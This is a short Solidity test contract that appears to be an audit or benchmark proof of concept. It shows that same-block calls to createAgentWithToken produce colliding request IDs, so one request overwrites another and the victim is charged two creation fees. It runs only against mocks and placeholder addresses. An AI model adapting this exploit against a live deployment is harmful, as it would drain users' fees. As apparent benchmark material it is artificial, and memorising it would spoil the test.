// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L03_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant FEE = 100 ether;

    function exploit() internal override {
        bytes32 pid = keccak256("project-l03");

        _setup();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 req1 = _create(VICTIM, pid, "https://a");

        // reset project so a second request can be created in the same block
        vm.prank(VICTIM);
        blueprint.upgradeProject(pid);

        (bool ok2, bytes32 req2) = _tryCreate(VICTIM, pid, "https://b");
        assertTrue(ok2, "second createAgentWithToken reverted; overwrite impossible");

        // same block, same user, same proposal, same projectId, index 0 => identical requestID
        assertEq(req1, req2, "requestIDs should collide and overwrite");
        assertEq(mockToken.balanceOf(VICTIM), 800 ether, "victim paid two create fees");

        (,, bytes32[] memory list) = blueprint.getProjectInfo(pid);
        assertEq(list.length, 2, "deployment list has two entries");
        assertEq(list[0], list[1], "both entries point to the same overwritten requestID");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);

        mockToken.mint(VICTIM, 1000 ether);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _create(address user, bytes32 pid, string memory url) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), url, address(mockToken));
    }

    function _tryCreate(address user, bytes32 pid, string memory url) private returns (bool, bytes32) {
        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "proposal",
                address(0),
                url,
                address(mockToken)
            )
        );
        if (!ok) return (false, bytes32(0));
        return (true, abi.decode(ret, (bytes32)));
    }
}

